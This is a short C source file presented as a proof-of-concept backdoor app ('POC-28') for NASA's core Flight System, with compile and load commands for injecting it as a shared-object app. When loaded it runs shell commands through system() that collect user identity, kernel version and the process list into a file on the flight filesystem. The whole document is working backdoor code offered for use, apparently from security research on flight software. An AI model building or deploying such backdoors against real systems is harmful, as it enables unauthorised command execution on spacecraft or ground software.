
/*
 * minimal_bd.c — Minimal cFS backdoor app (POC-28)
 * Compile: gcc -shared -fPIC -o bd_simple.so minimal_bd.c
 * Load:    ES_START_APP /cf/bd_simple.so BD_SimpleMain BDAPP 200 16384 0
 */
#include <stdlib.h>
#include "cfe.h"

void BD_SimpleMain(void) {
    CFE_ES_RegisterApp();
    /* Execute payload and capture output */
    system("id > /cf/bd_out.txt 2>&1");
    system("cat /proc/version >> /cf/bd_out.txt 2>&1");
    system("ps aux >> /cf/bd_out.txt 2>&1");
    CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
}
